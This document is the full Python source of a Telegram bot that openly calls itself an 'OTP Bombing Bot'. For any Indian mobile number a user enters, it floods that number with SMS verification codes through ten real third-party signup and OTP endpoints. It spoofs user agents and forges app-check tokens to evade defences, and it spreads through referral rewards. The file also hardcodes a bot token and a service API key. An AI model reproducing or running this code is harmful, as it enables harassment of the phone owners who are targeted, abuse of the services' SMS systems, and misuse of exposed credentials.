import os
import logging
import threading
import time
import random
import string
import json
import requests
from typing import Dict, Set
import telebot
from telebot import types

BOT_TOKEN = "8363296217:AAHswG8mFjyQDakh_T_uJ5JSo_APJ7W99Og"
MAX_USERS = 100000000000
REQUEST_DELAY = 0.5

CHANNEL_USERNAME = "@darkbomber01"
GROUP_LINK = "https://t.me/+GqipJUhhgbUzYTk1"
CHANNEL_ID = -1002917207448
GROUP_ID = -1002825577165

FIXED_ADMIN_IDS = {
    7216419737,
    8363296217,
}

ADMIN_FILE = "admins.json"

def load_admins():
    try:
        with open(ADMIN_FILE, 'r') as f:
            data = json.load(f)
            loaded_admins = set(data.get("admins", []))
            loaded_admins.update(FIXED_ADMIN_IDS)
            return loaded_admins
    except FileNotFoundError:
        return FIXED_ADMIN_IDS.copy()
    except Exception as e:
        logging.error(f"Error loading admins: {e}")
        return FIXED_ADMIN_IDS.copy()

def save_admins():
    try:
        data = {"admins": list(ADMIN_USER_IDS)}
        with open(ADMIN_FILE, 'w') as f:
            json.dump(data, f)
    except Exception as e:
        logging.error(f"Error saving admins: {e}")

ADMIN_USER_IDS = load_admins()

logging.basicConfig(
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    level=logging.INFO
)
logger = logging.getLogger(__name__)

bot = telebot.TeleBot(BOT_TOKEN)

active_sessions: Dict[int, Dict] = {}
user_sessions: Dict[int, str] = {}
bombing_threads: Dict[int, threading.Event] = {}

user_data = {}

urls = [
    "https://oms.satvacart.com/customer/auth/send_otp/",
    "https://api.workindia.in/api/auth/employer/check-user/",
    "https://communication.api.hungama.com/v1/communication/otp",
    "https://bfhlprodapigw.healthrx.co.in/phr-identity-module-prod/api/auth/request-otp",
    "https://production.apna.co/api/userprofile/v1/otp/",
    "https://app.trulymadly.com/api/auth/mobile/v1/send-otp",
    "https://nwaop.nuvamawealth.com/mwapi/api/Lead/GO",
    "https://vyaparapp.in/api/ftu/v3/send/otp",
    "https://crfdapi.crisfood.com/api/user/otp",
    "https://api2.ottplay.com/api/user-service/v1/generate-otp"
]

os_list = ["Windows NT 10.0; Win64; x64", "Macintosh; Intel Mac OS X 13_2_1",
           "Linux; Android 12; Pixel 5", "iPhone; CPU iPhone OS 16_0 like Mac OS X"]
browsers = ["Chrome/{}.0.0.0".format(random.randint(100, 139)),
            "Safari/{}.1.15".format(random.randint(500, 605)),
            "Firefox/{}.0".format(random.randint(100, 115))]

def generate_user_agent():
    return f"Mozilla/5.0 ({random.choice(os_list)}) AppleWebKit/537.36 (KHTML, like Gecko) {random.choice(browsers)}"

def generate_firebase_token(length=120):
    chars = string.ascii_letters + string.digits + "-_"
    return ''.join(random.choice(chars) for _ in range(length))

def generate_app_version():
    return str(random.randint(1200, 2000)), "{}.{}.{}".format(random.randint(5, 9), random.randint(0, 9), random.randint(0, 9))

def prepare_request_data(mobile):
    satvacart_data = { "phone_number": mobile}
    workindia_data = {"phone_no": mobile}
    hungama_data = {"mobileNo": mobile, "countryCode": "+91", "appCode": "un", "subject": "Register"}
    bajaj_data = {"mobileNumber": mobile}
    apna_data = {"phone_number": "91" + mobile, "retries": 0, "hash_type": "employer", "source": "employer"}
    trulymadly_data = f"country_code=91&mobile={mobile}"
    nuvama_data = {"contactInfo": mobile, "mode": "SMS"}
    vyapar_data = {"country_code": "91", "mobile": mobile}
    crisfood_data = f"phone=%2B91{mobile}"
    ottplay_data = {
        "otpFor": "SIGN_UP",
        "referrer": "OTT",
        "cellNumber": "91" + mobile,
        "authPayload": json.dumps({
            "otpFor": "SIGN_UP",
            "referrer": "OTT",
            "cellNumber": "91" + mobile
        })
    }
    
    return {
        "satvacart": satvacart_data,
        "workindia": workindia_data,
        "hungama": hungama_data,
        "bajaj": bajaj_data,
        "apna": apna_data,
        "trulymadly": trulymadly_data,
        "nuvama": nuvama_data,
        "vyapar": vyapar_data,
        "crisfood": crisfood_data,
        "ottplay": ottplay_data
    }

def send_request(url, mobile, stop_event):
    if stop_event.is_set():
        return
    
    headers = {
        "accept": "application/json, text/plain, */*",
        "accept-language": "en-GB,en-US;q=0.9,en;q=0.8",
        "user-agent": generate_user_agent()
    }
    
    request_data = prepare_request_data(mobile)

    try:
        if "workindia" in url:
            wi_headers = headers.copy()
            wi_headers.update({"content-type": "application/json", "origin": "https://www.workindia.in", "referer": "https://www.workindia.in/"})
            response = requests.post(url, headers=wi_headers, json=request_data["workindia"], timeout=10)

        elif "hungama" in url:
            hu_headers = headers.copy()
            hu_headers.update({"content-type": "application/json", "origin": "https://www.hungama.com", "referer": "https://www.hungama.com/", "country_code": "IN"})
            response = requests.post(url, headers=hu_headers, json=request_data["hungama"], timeout=10)

        elif "bajajfinservhealth" in url or "healthrx" in url:
            bj_headers = headers.copy()
            bj_headers.update({"content-type": "application/json", "origin": "https://www.bajajfinservhealth.in", "referer": "https://www.bajajfinservhealth.in/"})
            response = requests.post(url, headers=bj_headers, json=request_data["bajaj"], timeout=10)

        elif "apna.co" in url:
            apna_headers = headers.copy()
            apna_headers.update({"content-type": "application/json", "origin": "https://employer.apna.co", "referer": "https://employer.apna.co/", "x-firebase-appcheck": generate_firebase_token()})
            response = requests.post(url, headers=apna_headers, json=request_data["apna"], timeout=10)

        elif "trulymadly" in url:
            version_code, version_name = generate_app_version()
            tm_headers = headers.copy()
            tm_headers.update({"accept": "application/json, text/javascript, */*; q=0.01", "content-type": "application/x-www-form-urlencoded; charset=UTF-8", "origin": "https://trulymadly.com", "referer": "https://trulymadly.com/", "app_version_code": version_code, "app_version_name": version_name, "system-language": "en"})
            response = requests.post(url, headers=tm_headers, data=request_data["trulymadly"], timeout=10)

        elif "nuvamawealth" in url:
            nu_headers = headers.copy()
            nu_headers.update({"accept": "*/*", "content-type": "application/json", "origin": "https://onboarding.nuvamawealth.com", "referer": "https://onboarding.nuvamawealth.com/", "api-key": "c41121ed-b6fb-c9a6-bc9b-574c82929e7e"})
            response = requests.post(url, headers=nu_headers, json=request_data["nuvama"], timeout=10)
            time.sleep(5)

        elif "vyaparapp" in url:
            vy_headers = headers.copy()
            vy_headers.update({"content-type": "application/json", "accept": "application/json", "origin": "https://vyaparapp.in", "referer": "https://vyaparapp.in/"})
            response = requests.get(url, headers=vy_headers, params=request_data["vyapar"], timeout=10)

        elif "crfdapi.crisfood.com" in url:
            cf_headers = headers.copy()
            cf_headers.update({"content-type": "application/x-www-form-urlencoded", "origin": "https://crfdapi.crisfood.com", "referer": "https://crfdapi.crisfood.com/"})
            response = requests.post(url, headers=cf_headers, data=request_data["crisfood"], timeout=10)

        elif "ottplay.com" in url:
            ott_headers = headers.copy()
            ott_headers.update({
                "content-type": "application/json",
                "origin": "https://ottplay.com",
                "referer": "https://ottplay.com/",
                "x-client": "1016"
            })
            response = requests.post(url, headers=ott_headers, json=request_data["ottplay"], timeout=10)

        else:
            sv_headers = headers.copy()
            sv_headers.update({"origin": "https://www.satvacart.com", "referer": "https://www.satvacart.com/customer/account/login/"})
            response = requests.post(url, headers=sv_headers, data=request_data["satvacart"], timeout=10)

        logger.info(f"API Used: {url} - Status: {response.status_code}")

    except Exception as e:
        logger.error(f"Error in send_request: {str(e)}")

def bombing_worker(user_id: int, mobile: str, stop_event: threading.Event):
    session_count = 0
    
    while not stop_event.is_set():
        try:
            threads = []
            for url in urls:
                if stop_event.is_set():
                    break
                t = threading.Thread(target=send_request, args=(url, mobile, stop_event))
                t.start()
                threads.append(t)

            for t in threads:
                t.join()
                if stop_event.is_set():
                    break

            session_count += 1
            logger.info(f"User {user_id}: Completed session {session_count} for {mobile}")
            
            for _ in range(int(REQUEST_DELAY * 10)):
                if stop_event.is_set():
                    break
                time.sleep(0.1)
                
        except Exception as e:
            logger.error(f"Bombing worker error for user {user_id}: {e}")
            if not stop_event.is_set():
                time.sleep(1)

def is_admin(user_id):
    return user_id in ADMIN_USER_IDS

def is_fixed_admin(user_id):
    return user_id in FIXED_ADMIN_IDS

def check_membership(user_id):
    try:
        channel_member = bot.get_chat_member(CHANNEL_ID, user_id)
        group_member = bot.get_chat_member(GROUP_ID, user_id)
        
        return (channel_member.status in ['member', 'administrator', 'creator'] and
                group_member.status in ['member', 'administrator', 'creator'])
    except Exception as e:
        logger.error(f"Error checking membership: {e}")
        return False

def generate_referral_code(user_id):
    code = ''.join(random.choices(string.ascii_uppercase + string.digits, k=6))
    return code

def get_user_bombing_limit(user_id):
    if is_admin(user_id):
        return 999999
    
    if user_id not in user_data:
        user_data[user_id] = {
            "bombing_count": 0,
            "referral_code": generate_referral_code(user_id),
            "referred_by": None,
            "referral_count": 0
        }
    
    limit = 3
    limit += user_data[user_id]["referral_count"] * 3
    
    return limit

def increment_bombing_count(user_id):
    if is_admin(user_id):
        return
    
    if user_id not in user_data:
        user_data[user_id] = {
            "bombing_count": 0,
            "referral_code": generate_referral_code(user_id),
            "referred_by": None,
            "referral_count": 0
        }
    
    user_data[user_id]["bombing_count"] += 1

def get_remaining_bombings(user_id):
    if is_admin(user_id):
        return 999999
    
    if user_id not in user_data:
        return 3
    
    limit = get_user_bombing_limit(user_id)
    used = user_data[user_id]["bombing_count"]
    
    return max(0, limit - used)

@bot.message_handler(commands=['start'])
def start_command(message):
    user_id = message.from_user.id
    text = message.text.strip()
    
    referral_code = None
    if len(text.split()) > 1:
        referral_code = text.split()[1]
    
    if not is_admin(user_id) and not check_membership(user_id):
        markup = types.InlineKeyboardMarkup()
        channel_btn = types.InlineKeyboardButton("Join Channel", url=f"https://t.me/{CHANNEL_USERNAME[1:]}")
        group_btn = types.InlineKeyboardButton("Join Group", url=GROUP_LINK)
        check_btn = types.InlineKeyboardButton("Check Membership", callback_data="check_membership")
        markup.add(channel_btn, group_btn)
        markup.add(check_btn)
        
        bot.reply_to(message,
            "🔰 Welcome to OTP Bombing Bot \n\n"
            "To use this bot, you must join our channel and group:\n\n"
            "After joining, click the 'Check Membership' button below.",
            parse_mode='Markdown',
            reply_markup=markup
        )
        return
    
    remaining = get_remaining_bombings(user_id)
    if remaining <= 0 and not is_admin(user_id):
        bot.reply_to(message,
            "❌ Bombing Limit Reached!\n\n"
            "You have used all your free bombing attempts.\n\n"
            "💡 Get More Attempts:\n"
            "Refer friends and get 3 free bombings for each referral!\n\n"
            f"Your referral code: {user_data[user_id]['referral_code']}\n"
            "Share this code with your friends.\n\n"
            "Use /referral to see your referral stats.",
            parse_mode='Markdown'
        )
        return
    
    if referral_code and user_id not in user_data and not is_admin(user_id):
        for ref_user_id, data in user_data.items():
            if data["referral_code"] == referral_code and ref_user_id != user_id:
                user_data[user_id] = {
                    "bombing_count": 0,
                    "referral_code": generate_referral_code(user_id),
                    "referred_by": ref_user_id,
                    "referral_count": 0
                }
                user_data[ref_user_id]["referral_count"] += 1
                bot.send_message(ref_user_id,
                    f"🎉 New referral! User {user_id} joined using your code.\n"
                    f"You earned 3 extra bombing attempts!\n"
                    f"Total referrals: {user_data[ref_user_id]['referral_count']}")
                break
    
    if len(active_sessions) >= MAX_USERS:
        bot.reply_to(message, "❌ Server is at full capacity. Please try again later.")
        return
    
    if user_id in active_sessions:
        bot.reply_to(message, "⚠️ You already have an active bombing session. Use /stop to stop it first.")
        return
    
    user_sessions[user_id] = "waiting_for_number"
    
    remaining = get_remaining_bombings(user_id)
    admin_status = " 👑 ADMIN" if is_admin(user_id) else ""
    
    bot.reply_to(message,
        f"🔰 OTP Bombing Bot Started{admin_status} 🔰\n\n"
        f"📊 Remaining Bombings: {remaining}\n\n"
        "Please enter the mobile number (without +91):\n"
        "Example: 9876543210\n\n"
        "Use /stop to cancel at any time.",
        parse_mode='Markdown'
    )

@bot.callback_query_handler(func=lambda call: call.data == "check_membership")
def check_membership_callback(call):
    user_id = call.from_user.id
    
    if is_admin(user_id) or check_membership(user_id):
        bot.edit_message_text(
            "✅ Membership Verified!\n\n"
            "You have successfully joined both channel and group.\n\n"
            "Use /start to begin OTP bombing.",
            call.message.chat.id,
            call.message.message_id,
            parse_mode='Markdown'
        )
    else:
        bot.answer_callback_query(call.id, "❌ Please join both channel and group first!", show_alert=True)

@bot.message_handler(commands=['stop'])
def stop_bombing_command(message):
    user_id = message.from_user.id
    
    if user_id in bombing_threads:
        bombing_threads[user_id].set()
        del bombing_threads[user_id]
    
    if user_id in active_sessions:
        mobile = active_sessions[user_id]['mobile']
        del active_sessions[user_id]
        bot.reply_to(message, f"✅ OTP bombing stopped for: {mobile}", parse_mode='Markdown')
    else:
        bot.reply_to(message, "❌ No active bombing session found.")

@bot.message_handler(commands=['stats'])
def stats_command(message):
    user_id = message.from_user.id
    active_users = len(active_sessions)
    total_capacity = MAX_USERS
    
    admin_status = " 👑 ADMIN" if is_admin(user_id) else ""
    remaining = get_remaining_bombings(user_id)
    
    if is_admin(user_id):
        referral_code = "ADMIN - NO LIMIT"
        referral_count = "ADMIN"
    elif user_id in user_data:
        referral_code = user_data[user_id]["referral_code"]
        referral_count = user_data[user_id]["referral_count"]
    else:
        referral_code = "Not generated yet"
        referral_count = 0
    
    stats_text = (
        f"📊 Bot Statistics{admin_status}\n\n"
        f"👥 Active Users: {active_users}\n"
        f"🏢 Total Capacity: {total_capacity}\n"
        f"💣 Your Remaining Bombings: {remaining}\n"
        f"📤 Your Referrals: {referral_count}\n"
        f"🔗 Your Referral Code: {referral_code}\n\n"
        f"🟢 Status: Operational\n\n"
        f"Use /start to begin OTP bombing"
    )
    
    bot.reply_to(message, stats_text, parse_mode='Markdown')

@bot.message_handler(commands=['referral'])
def referral_command(message):
    user_id = message.from_user.id
    
    if is_admin(user_id):
        bot.reply_to(message,
            "👑 ADMIN STATUS\n\n"
            "You have unlimited bombing access!\n\n"
            "Use /admin to manage bot settings.",
            parse_mode='Markdown'
        )
        return
    
    if user_id not in user_data:
        user_data[user_id] = {
            "bombing_count": 0,
            "referral_code": generate_referral_code(user_id),
            "referred_by": None,
            "referral_count": 0
        }
    
    referral_code = user_data[user_id]["referral_code"]
    referral_count = user_data[user_id]["referral_count"]
    remaining = get_remaining_bombings(user_id)
    
    bot_username = bot.get_me().username
    referral_link = f"https://t.me/{bot_username}?start={referral_code}"
    
    referral_text = (
        f"🎯 Referral Program\n\n"
        f"📊 Your Stats:\n"
        f"• Total Referrals: {referral_count}\n"
        f"• Remaining Bombings: {remaining}\n\n"
        f"🔗 Your Referral Code:\n"
        f"`{referral_code}`\n\n"
        f"📤 Your Referral Link:\n"
        f"`{referral_link}`\n\n"
        f"💡 How it works:\n"
        f"• Share your code/link with friends\n"
        f"• Get 3 FREE bombings for each referral\n"
        f"• Your friends also get 3 free bombings\n\n"
        f"Use /stats to see complete statistics"
    )
    
    markup = types.InlineKeyboardMarkup()
    share_btn = types.InlineKeyboardButton("Share Referral Link", url=f"https://t.me/share/url?url={referral_link}&text=Join%20this%20awesome%20OTP%20Bombing%20Bot!")
    markup.add(share_btn)
    
    bot.reply_to(message, referral_text, parse_mode='Markdown', reply_markup=markup)

@bot.message_handler(commands=['admin'])
def admin_command(message):
    user_id = message.from_user.id
    
    if not is_admin(user_id):
        bot.reply_to(message, "❌ This command is for admins only.")
        return
    
    total_users = len(user_data)
    active_bombings = len(active_sessions)
    
    admin_text = (
        f"👑 ADMIN PANEL\n\n"
        f"📊 Statistics:\n"
        f"• Total Users: {total_users}\n"
        f"• Active Bombings: {active_bombings}\n"
        f"• Server Capacity: {len(active_sessions)}/{MAX_USERS}\n"
        f"• Total Admins: {len(ADMIN_USER_IDS)}\n"
        f"• Fixed Admins: {len(FIXED_ADMIN_IDS)}\n"
        f"• Removable Admins: {len(ADMIN_USER_IDS) - len(FIXED_ADMIN_IDS)}\n\n"
        f"⚙️ Commands:\n"
        f"• /broadcast - Broadcast message to all users\n"
        f"• /addadmin [user_id] - Add new admin\n"
        f"• /removeadmin [user_id] - Remove admin\n"
        f"• /userstats [user_id] - Check user statistics\n"
        f"• /listadmins - List all admins\n"
    )
    
    bot.reply_to(message, admin_text, parse_mode='Markdown')

@bot.message_handler(commands=['addadmin'])
def add_admin_command(message):
    user_id = message.from_user.id
    
    if not is_admin(user_id):
        bot.reply_to(message, "❌ This command is for admins only.")
        return
    
    try:
        command_parts = message.text.split()
        if len(command_parts) < 2:
            bot.reply_to(message, "❌ Usage: /addadmin [user_id]")
            return
        
        new_admin_id = int(command_parts[1])
        
        if new_admin_id in ADMIN_USER_IDS:
            bot.reply_to(message, f"❌ User {new_admin_id} is already an admin.")
            return
            
        ADMIN_USER_IDS.add(new_admin_id)
        save_admins()
        
        bot.reply_to(message, f"✅ User {new_admin_id} has been added as admin.", parse_mode='Markdown')
        
        try:
            bot.send_message(new_admin_id,
                "👑 You have been promoted to ADMIN!\n\n"
                "You now have unlimited bombing access and admin privileges.\n\n"
                "Use /admin to see admin commands.",
                parse_mode='Markdown'
            )
        except:
            pass
            
    except ValueError:
        bot.reply_to(message, "❌ Invalid user ID format.")

@bot.message_handler(commands=['removeadmin'])
def remove_admin_command(message):
    user_id = message.from_user.id
    
    if not is_admin(user_id):
        bot.reply_to(message, "❌ This command is for admins only.")
        return
    
    try:
        command_parts = message.text.split()
        if len(command_parts) < 2:
            bot.reply_to(message, "❌ Usage: /removeadmin [user_id]\n\nCurrent admins:\n" + 
                        "\n".join([f"• {admin_id}" for admin_id in ADMIN_USER_IDS]))
            return
        
        admin_to_remove = int(command_parts[1])
        
        if admin_to_remove == user_id:
            bot.reply_to(message, "❌ You cannot remove yourself as admin.")
            return
        
        if admin_to_remove in FIXED_ADMIN_IDS:
            bot.reply_to(message, "❌ This admin cannot be removed (Fixed Admin).")
            return
        
        if admin_to_remove not in ADMIN_USER_IDS:
            bot.reply_to(message, f"❌ User {admin_to_remove} is not an admin.")
            return
        
        ADMIN_USER_IDS.remove(admin_to_remove)
        save_admins()
        
        bot.reply_to(message, f"✅ User {admin_to_remove} has been removed from admin privileges.", parse_mode='Markdown')
        
        try:
            bot.send_message(admin_to_remove,
                "🔻 Admin Privileges Removed\n\n"
                "Your admin privileges have been revoked.\n"
                "You no longer have unlimited bombing access.",
                parse_mode='Markdown'
            )
        except:
            pass
            
    except ValueError:
        bot.reply_to(message, "❌ Invalid user ID format.")
    except Exception as e:
        logger.error(f"Error in remove_admin_command: {e}")
        bot.reply_to(message, f"❌ Error: {str(e)}")

@bot.message_handler(commands=['listadmins'])
def list_admins_command(message):
    user_id = message.from_user.id
    
    if not is_admin(user_id):
        bot.reply_to(message, "❌ This command is for admins only.")
        return
    
    admin_list_text = "👑 Admin List:\n\n"
    
    admin_list_text += "🔒 Fixed Admins (Cannot be removed):\n"
    for admin_id in FIXED_ADMIN_IDS:
        if admin_id == user_id:
            admin_list_text += f"• {admin_id} (You) 🔒\n"
        else:
            admin_list_text += f"• {admin_id} 🔒\n"
    
    admin_list_text += "\n👤 Removable Admins:\n"
    removable_found = False
    for admin_id in ADMIN_USER_IDS:
        if admin_id not in FIXED_ADMIN_IDS:
            removable_found = True
            if admin_id == user_id:
                admin_list_text += f"• {admin_id} (You)\n"
            else:
                admin_list_text += f"• {admin_id}\n"
    
    if not removable_found:
        admin_list_text += "No removable admins\n"
    
    admin_list_text += f"\nTotal Admins: {len(ADMIN_USER_IDS)}"
    
    bot.reply_to(message, admin_list_text, parse_mode='Markdown')

@bot.message_handler(commands=['broadcast'])
def broadcast_command(message):
    user_id = message.from_user.id
    
    if not is_admin(user_id):
        bot.reply_to(message, "❌ This command is for admins only.")
        return
    
    try:
        command_parts = message.text.split(maxsplit=1)
        if len(command_parts) < 2:
            bot.reply_to(message, "❌ Usage: /broadcast [message]")
            return
        
        broadcast_message = command_parts[1]
        
        markup = types.InlineKeyboardMarkup()
        confirm_btn = types.InlineKeyboardButton("✅ Yes, Send Broadcast", callback_data="confirm_broadcast")
        cancel_btn = types.InlineKeyboardButton("❌ Cancel", callback_data="cancel_broadcast")
        markup.add(confirm_btn, cancel_btn)
        
        preview_text = (
            f"📢 Broadcast Preview:\n\n"
            f"{broadcast_message}\n\n"
            f"Total Users: {len(user_data)}\n"
            f"Are you sure you want to send this to all users?"
        )
        
        bot.reply_to(message, preview_text, parse_mode='Markdown', reply_markup=markup)
        
        active_sessions[user_id] = {
            'broadcast_message': broadcast_message,
            'broadcast_time': time.time()
        }
        
    except Exception as e:
        bot.reply_to(message, f"❌ Error: {str(e)}")

@bot.callback_query_handler(func=lambda call: call.data == "confirm_broadcast")
def confirm_broadcast_callback(call):
    user_id = call.from_user.id
    
    if not is_admin(user_id):
        bot.answer_callback_query(call.id, "❌ You are not authorized!", show_alert=True)
        return
    
    if user_id not in active_sessions or 'broadcast_message' not in active_sessions[user_id]:
        bot.answer_callback_query(call.id, "❌ No broadcast message found!", show_alert=True)
        return
    
    broadcast_message = active_sessions[user_id]['broadcast_message']
    
    bot.edit_message_text(
        "🔄 Sending broadcast to all users...",
        call.message.chat.id,
        call.message.message_id,
        parse_mode='Markdown'
    )
    
    sent_count = 0
    failed_count = 0
    
    for target_user_id in user_data.keys():
        try:
            bot.send_message(target_user_id, 
                f"📢 Announcement from Admin:\n\n{broadcast_message}",
                parse_mode='Markdown'
            )
            sent_count += 1
            time.sleep(0.1)
        except Exception as e:
            logger.error(f"Failed to send broadcast to {target_user_id}: {e}")
            failed_count += 1
    
    result_text = (
        f"✅ Broadcast Completed!\n\n"
        f"✅ Successfully sent: {sent_count}\n"
        f"❌ Failed: {failed_count}\n"
        f"📊 Total attempts: {len(user_data)}"
    )
    
    bot.edit_message_text(
        result_text,
        call.message.chat.id,
        call.message.message_id,
        parse_mode='Markdown'
    )
    
    if user_id in active_sessions:
        del active_sessions[user_id]

@bot.callback_query_handler(func=lambda call: call.data == "cancel_broadcast")
def cancel_broadcast_callback(call):
    user_id = call.from_user.id
    
    bot.edit_message_text(
        "❌ Broadcast cancelled.",
        call.message.chat.id,
        call.message.message_id,
        parse_mode='Markdown'
    )
    
    if user_id in active_sessions and 'broadcast_message' in active_sessions[user_id]:
        del active_sessions[user_id]

@bot.message_handler(commands=['userstats'])
def userstats_command(message):
    user_id = message.from_user.id
    
    if not is_admin(user_id):
        bot.reply_to(message, "❌ This command is for admins only.")
        return
    
    try:
        command_parts = message.text.split()
        if len(command_parts) < 2:
            bot.reply_to(message, "❌ Usage: /userstats [user_id]")
            return
        
        target_user_id = int(command_parts[1])
        
        is_admin_user = target_user_id in ADMIN_USER_IDS
        is_fixed_admin_user = target_user_id in FIXED_ADMIN_IDS
        
        if target_user_id in user_data:
            data = user_data[target_user_id]
            bombing_count = data["bombing_count"]
            referral_code = data["referral_code"]
            referral_count = data["referral_count"]
            referred_by = data["referred_by"]
            limit = get_user_bombing_limit(target_user_id)
            remaining = max(0, limit - bombing_count)
            
            referred_by_info = ""
            if referred_by:
                referred_by_info = f"Referred by: User {referred_by}"
            
            stats_text = (
                f"👤 User Statistics\n\n"
                f"ID: {target_user_id}\n"
                f"Admin: {'Yes 👑' if is_admin_user else 'No'}\n"
                f"Fixed Admin: {'Yes 🔒' if is_fixed_admin_user else 'No'}\n\n"
                f"📊 Usage Stats:\n"
                f"• Bombings used: {bombing_count}\n"
                f"• Bombing limit: {limit}\n"
                f"• Remaining bombings: {remaining}\n\n"
                f"📤 Referral Stats:\n"
                f"• Referral code: {referral_code}\n"
                f"• Referral count: {referral_count}\n"
                f"{referred_by_info}"
            )
        else:
            stats_text = (
                f"👤 User Statistics\n\n"
                f"ID: {target_user_id}\n"
                f"Admin: {'Yes 👑' if is_admin_user else 'No'}\n"
                f"Fixed Admin: {'Yes 🔒' if is_fixed_admin_user else 'No'}\n\n"
                f"📊 Usage Stats:\n"
                f"• Bombings used: 0\n"
                f"• Bombing limit: 3\n"
                f"• Remaining bombings: 3\n\n"
                f"📤 Referral Stats:\n"
                f"• User has not started using the bot yet"
            )
        
        bot.reply_to(message, stats_text, parse_mode='Markdown')
        
    except ValueError:
        bot.reply_to(message, "❌ Invalid user ID format.")
    except Exception as e:
        bot.reply_to(message, f"❌ Error: {str(e)}")

@bot.message_handler(func=lambda message: True)
def handle_all_messages(message):
    user_id = message.from_user.id
    text = message.text.strip()
    
    if not is_admin(user_id) and not check_membership(user_id):
        markup = types.InlineKeyboardMarkup()
        channel_btn = types.InlineKeyboardButton("Join Channel", url=f"https://t.me/{CHANNEL_USERNAME[1:]}")
        group_btn = types.InlineKeyboardButton("Join Group", url=GROUP_LINK)
        check_btn = types.InlineKeyboardButton("Check Membership", callback_data="check_membership")
        markup.add(channel_btn, group_btn)
        markup.add(check_btn)
        
        bot.reply_to(message,
            "❌ Access Denied!\n\n"
            "You must join our channel and group to use this bot.\n\n"
            f"📢 Channel: {CHANNEL_USERNAME}\n"
            f"👥 Group: {GROUP_LINK}\n\n"
            "After joining, click the 'Check Membership' button.",
            parse_mode='Markdown',
            reply_markup=markup
        )
        return
    
    if user_id not in user_sessions:
        bot.reply_to(message, "Please use /start to begin OTP bombing.")
        return
    
    remaining = get_remaining_bombings(user_id)
    if remaining <= 0 and not is_admin(user_id):
        bot.reply_to(message,
            "❌ Bombing Limit Reached!\n\n"
            "You have used all your free bombing attempts.\n\n"
            "💡 Get More Attempts:\n"
            "Refer friends and get 3 free bombings for each referral!\n\n"
            f"Your referral code: {user_data[user_id]['referral_code']}\n"
            "Share this code with your friends.\n\n"
            "Use /referral to see your referral stats.",
            parse_mode='Markdown'
        )
        del user_sessions[user_id]
        return
    
    if user_sessions[user_id] == "waiting_for_number":
        if text.isdigit() and len(text) == 10 and text.startswith(('6', '7', '8', '9')):
            mobile = text
            
            if user_id in active_sessions:
                bot.reply_to(message, "⚠️ You already have an active session. Use /stop first.")
                return
            
            stop_event = threading.Event()
            bombing_threads[user_id] = stop_event
            
            active_sessions[user_id] = {
                'mobile': mobile,
                'start_time': time.time(),
                'stop_event': stop_event
            }
            
            del user_sessions[user_id]
            
            increment_bombing_count(user_id)
            remaining = get_remaining_bombings(user_id)
            
            thread = threading.Thread(target=bombing_worker, args=(user_id, mobile, stop_event))
            thread.daemon = True
            thread.start()
            
            admin_status = " 👑 ADMIN" if is_admin(user_id) else ""
            
            bot.reply_to(message,
                f"🎯 OTP Bombing Started!{admin_status}\n\n"
                f"📱 Target: {mobile}\n"
                f"⏰ Started at: {time.strftime('%Y-%m-%d %H:%M:%S')}\n"
                f"💣 Remaining Bombings: {remaining}\n\n"
                f"Bombing in progress...\n"
                f"Use /stop to terminate bombing.",
                parse_mode='Markdown'
            )
        else:
            bot.reply_to(message,
                "❌ Invalid mobile number!\n\n"
                "Please enter a valid 10-digit Indian mobile number:\n"
                "Example: 9876543210",
                parse_mode='Markdown'
            )

def main():
    global ADMIN_USER_IDS
    ADMIN_USER_IDS = load_admins()
    
    print(f"🤖 OTP Bombing Bot is running...")
    print(f"👑 Admin users: {ADMIN_USER_IDS}")
    print(f"🔒 Fixed admins: {FIXED_ADMIN_IDS}")
    print(f"📊 Total users: {len(user_data)}")
    
    bot.infinity_polling()

if __name__ == "__main__":
    main()